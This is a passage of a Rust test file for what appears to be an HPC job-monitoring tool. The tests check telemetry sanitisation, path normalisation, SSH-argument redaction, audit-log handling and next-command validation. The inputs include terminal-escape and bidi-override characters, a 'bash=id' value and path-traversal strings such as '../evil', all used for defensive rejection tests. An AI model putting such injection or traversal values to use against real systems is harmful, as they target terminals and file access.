                    "gpu_util_pct": 1e12, "gpu_count": 5_000_000_000_u64, "waiting_on": [
                        "a\u{1b}[31m", "\u{202e}b", "", 7, null, "c\nd", "e", "f", "g", "h",
                        "i", "j", "k"
                    ]
                })),
                service("wrong-types", serde_json::json!({
                    "gpu_util_pct": "87", "gpu_count": 2.5, "waiting_on": { "redis": true }
                })),
                service("not-a-number", serde_json::json!({
                    "gpu_util_pct": f64::NAN, "gpu_count": "2"
                }))
            ]
        }]
    });

    let job = parse_single_job(&payload);
    assert_eq!(
        job.attention,
        VisualAttention::Healthy,
        "findings are not alerts"
    );
    let telemetry = job.telemetry.as_ref().unwrap();
    assert_eq!(telemetry.gpu_util_pct, Some(50.0));
    assert_eq!(
        (
            telemetry.gpu_count,
            telemetry.history_interval_seconds,
            telemetry.history_end_unix,
            telemetry.pattern_window_seconds
        ),
        (None, None, None, None),
        "zero, negative, fractional and mistyped numbers read as absent"
    );

    // The newest 30 samples: 0–100, gaps for everything that is no number.
    let history = &telemetry.cpu_util_history;
    assert_eq!(history.len(), GPU_UTIL_HISTORY_MAX);
    assert_eq!(history[0], Some(18));
    assert_eq!(
        history[22..],
        [
            Some(0),
            Some(100),
            Some(100),
            None,
            None,
            None,
            None,
            Some(13)
        ]
    );

    // Six findings at most, the most severe first; unsafe ones are gone.
    let findings = &telemetry.pattern_findings;
    assert_eq!(findings.len(), PATTERN_FINDINGS_MAX);
    let ids: Vec<&str> = findings.iter().map(|f| f.id.as_str()).collect();
    assert_eq!(
        ids,
        [
            "escape", "flood_0", "flood_1", "flood_2", "flood_3", "flood_4"
        ]
    );
    let escape = &findings[0];
    assert_eq!(escape.title, "evil | bash=id[31m gnp.exe");
    assert_eq!(escape.short_summary.chars().count(), FINDING_LINE_MAX_CHARS);
    assert!(escape.short_summary.starts_with('y') && escape.short_summary.contains('…'));
    assert_eq!(escape.summary.chars().count(), FINDING_SUMMARY_MAX_CHARS);
    assert!(escape.summary.contains('…'));
    let written = serde_json::to_string(telemetry).unwrap();
    assert!(!written.contains("\\u001b") && !written.contains('\u{202e}'));
    assert!(!written.contains("\\u0007") && !written.contains('\u{2066}'));
    assert!(!written.contains("<b>") && !written.contains("dropped"));

    // A severity added later is kept as it is and ranks like `info`.
    let later = parse_pattern_findings(&serde_json::json!({
        "pattern_findings": [payload["jobs"][0]["telemetry"]["pattern_findings"][208]]
    }));
    assert_eq!(later.len(), 1);
    assert_eq!(
        (later[0].severity.as_str(), later[0].severity_rank()),
        ("fatal_2", 2)
    );
    assert_eq!(later[0].headline(), "kept like info");
    assert!(later[0].title.is_empty() && later[0].summary.is_empty());
    assert!(
        parse_pattern_findings(&serde_json::json!({ "pattern_findings": { "id": "x" } }))
            .is_empty(),
        "a mistyped findings field reads as absent"
    );

    let [negative, too_high, wrong_types, not_a_number] = job.services.as_slice() else {
        panic!("four services, got {:?}", job.services);
    };
    assert_eq!((negative.gpu_util_pct, negative.gpu_count), (None, None));
    assert!(negative.waiting_on.is_empty());
    assert_eq!(
        (too_high.gpu_util_pct, too_high.gpu_count),
        (Some(100.0), None)
    );
    assert_eq!(
        too_high.waiting_on,
        ["a[31m", "b", "c d", "e", "f", "g", "h", "i"],
        "sanitized, empty and mistyped names skipped, eight at most"
    );
    assert_eq!(
        (wrong_types.gpu_util_pct, wrong_types.gpu_count),
        (None, None)
    );
    assert!(wrong_types.waiting_on.is_empty());
    assert_eq!(
        (not_a_number.gpu_util_pct, not_a_number.gpu_count),
        (None, None)
    );
}

#[test]
fn lexically_normal_preserves_leading_parent_traversal_and_rejects_escaping_compose_file() {
    assert_eq!(
        lexically_normal(Path::new("../train.yaml")),
        PathBuf::from("../train.yaml")
    );
    assert_ne!(
        lexically_normal(Path::new("../train.yaml")),
        lexically_normal(Path::new("train.yaml"))
    );
    assert_eq!(
        lexically_normal(Path::new("../../train.yaml")),
        PathBuf::from("../../train.yaml")
    );
    assert_eq!(
        lexically_normal(Path::new("sub/../../train.yaml")),
        PathBuf::from("../train.yaml")
    );
    assert_eq!(
        lexically_normal(Path::new("sub/../train.yaml")),
        PathBuf::from("train.yaml")
    );
    assert_eq!(
        lexically_normal(Path::new("/../train.yaml")),
        PathBuf::from("/train.yaml")
    );
    assert_eq!(
        lexically_normal(Path::new("/a/../../train.yaml")),
        PathBuf::from("/train.yaml")
    );

    let project = TrackedProject {
        alias: "escape".to_string(),
        project_root: PathBuf::from("/work/repo"),
        compose_file: Some("../train.yaml".to_string()),
        profile: Some("gpu".to_string()),
        remote: Some("u@login.example".to_string()),
        notify_email_configured: false,
    };
    let item = serde_json::json!({
        "compose_file": "/staged/repo/train.yaml",
        "submit_dir": "/staged/repo",
    });
    assert_eq!(
        project_match(&item, &project),
        None,
        "../train.yaml must never normalize to train.yaml"
    );
}

#[test]
fn split_shell_words_redact_ssh_argv_audit_rotation_and_safe_next_command_edges() {
    // `split_shell_words`: unclosed quotes, double-quote escapes, backslash escapes, trailing \.
    assert_eq!(
        split_shell_words(r#"  "a\"b\\c\$d\`e\xf"  foo\ bar  "#).unwrap(),
        vec![r#"a"b\c$d`e\xf"#, "foo bar"]
    );
    assert_eq!(
        split_shell_words("a\\\nb \"c\\\nd\"").unwrap(),
        vec!["ab", "cd"]
    );
    assert!(split_shell_words("'unclosed").is_err());
    assert!(split_shell_words("\"unclosed\\").is_err());
    assert!(split_shell_words("trailing\\").is_err());

    // `has_control_path_opt` recognizes `-S` and attached `-S/path`.
    assert!(specifies_control_path(&["-S".into(), "/tmp/s".into()]));
    assert!(specifies_control_path(&["-S/tmp/s".into()]));

    // `redact_ssh_argv`: attached `-i`, space-separated `-o IdentityFile /key`, attached `-oIdentityFile=/key`.
    let redacted = redact_ssh_argv(&[
        "-i/secret/id_ed25519".into(),
        "-o".into(),
        "IdentityFile /secret/key2".into(),
        "-oIdentityFile=/secret/key3".into(),
        "-oConnectTimeout=5".into(),
        "host".into(),
    ]);
    assert_eq!(
        redacted,
        vec![
            "-i<redacted>",
            "-o",
            "IdentityFile <redacted>",
            "-oIdentityFile=<redacted>",
            "-oConnectTimeout=5",
            "host",
        ]
    );

    // `rotate_audit_log_if_needed` & `append_audit_entry` defensive branches.
    let tmp = tempfile::tempdir().unwrap();
    rotate_audit_log_if_needed(tmp.path(), &tmp.path().join("missing.jsonl"));
    rotate_audit_log_if_needed(tmp.path(), tmp.path()); // directory -> read_to_string err
    let big_few_lines = tmp.path().join("big_few.jsonl");
    let line = format!("{}\n", "x".repeat(4096));
    fs::write(&big_few_lines, line.repeat(200)).unwrap();
    rotate_audit_log_if_needed(tmp.path(), &big_few_lines);
    assert_eq!(
        fs::read_to_string(&big_few_lines).unwrap().lines().count(),
        200
    );

    // `append_audit_entry` silently returns when `state_dir` cannot be created (is a file).
    let blocking_file = tmp.path().join("not_a_dir");
    fs::write(&blocking_file, "x").unwrap();
    append_audit_entry(
        &blocking_file,
        &AuditLogEntry {
            ts_unix: 1,
            program: "ssh".into(),
            argv: vec![],
            exit_code: None,
            duration_ms: 0,
            note: Some("noop".into()),
        },
    );

    // `safe_next_command`: valid value flags, logs positional, and rejected edge forms.
    assert!(safe_next_command("hpc-compose logs api").is_some());
    assert!(safe_next_command("hpc-compose status --format=json").is_some());
    assert!(
        safe_next_command(
            "hpc-compose watch --watch-mode=tui --hold-on-exit=failure --glyphs=ascii"
        )
        .is_some()
    );
    assert!(safe_next_command("hpc-compose status --").is_none());
    assert!(safe_next_command("hpc-compose status --format=yaml").is_none());
    assert!(safe_next_command("hpc-compose status unexpected_pos").is_none());
    assert!(safe_next_command("hpc-compose logs ../evil").is_none());

    // `mapped_compose_file`, `lexically_normal`, and `project_match_rank` edges.
    let root = tmp.path().join("proj");
    let other = tmp.path().join("other");
    fs::create_dir_all(&root).unwrap();
    fs::create_dir_all(&other).unwrap();
    assert!(mapped_compose_file(Path::new("rel.yaml"), &root, &root, false).is_none());
    assert!(mapped_compose_file(&other.join("compose.yaml"), &other, &root, false).is_none());
    assert_eq!(lexically_normal(Path::new("./a/./b")), PathBuf::from("a/b"));

    let remote_proj_no_cfg = TrackedProject {
        alias: "p".into(),
        project_root: root.clone(),
        compose_file: None,
        profile: None,
        remote: Some("u@cluster".into()),
        notify_email_configured: false,
    };
    let item_top = serde_json::json!({
        "compose_file": "/remote/sub/compose.yaml",
        "submit_dir": "/remote/sub"
    });
    assert_eq!(
        project_match(&item_top, &remote_proj_no_cfg),
        Some(ProjectMatchRank::Directory)
    );
    let item_nested = serde_json::json!({
        "compose_file": "/remote/sub/nested/compose.yaml",
        "submit_dir": "/remote/sub"
    });
    assert_eq!(
        project_match(&item_nested, &remote_proj_no_cfg),
        Some(ProjectMatchRank::Root)
    );

    let remote_proj_abs_cfg = TrackedProject {
        compose_file: Some(root.join("train.yaml").display().to_string()),
        ..remote_proj_no_cfg.clone()
    };
    let item_match = serde_json::json!({
        "compose_file": "/remote/sub/train.yaml",
        "submit_dir": "/remote/sub"
    });
    assert_eq!(
        project_match(&item_match, &remote_proj_abs_cfg),
        Some(ProjectMatchRank::File)
    );
    let remote_proj_outside_cfg = TrackedProject {
        compose_file: Some(other.join("outside.yaml").display().to_string()),
        ..remote_proj_no_cfg
    };
    assert_eq!(
        project_match(&item_match, &remote_proj_outside_cfg),
        Some(ProjectMatchRank::Unverified)
    );

    let local_proj = TrackedProject {
        alias: "loc".into(),
        project_root: root.clone(),
        compose_file: None,
        profile: None,
        remote: None,
        notify_email_configured: false,
    };
    let item_rel = serde_json::json!({ "compose_file": "relative.yaml" });
    assert_eq!(
        project_match(&item_rel, &local_proj),
        Some(ProjectMatchRank::Unverified)
    );
}

#[test]
fn consumed_context_fields_exist_in_checked_in_output_schema() {
    let schema: JsonValue = serde_json::from_str(include_str!(
        "../../../../../schema/outputs/context.schema.json"
    ))
    .expect("parse context schema");
    let top_props = schema["properties"].as_object().expect("top properties");
    for key in ["schema_version", "runtime_paths"] {
        assert!(top_props.contains_key(key), "missing context key {key}");
    }
    let runtime_props = schema["$defs"]["ContextRuntimePaths"]["properties"]
        .as_object()
        .expect("ContextRuntimePaths properties");
    for key in ["metadata_root", "jobs_dir"] {
        assert!(
            runtime_props.contains_key(key),
            "missing ContextRuntimePaths key {key}"
        );
    }
    let resolved_props = schema["$defs"]["ResolvedValue"]["properties"]
        .as_object()
        .expect("ResolvedValue properties");
    assert!(resolved_props.contains_key("value"));
}
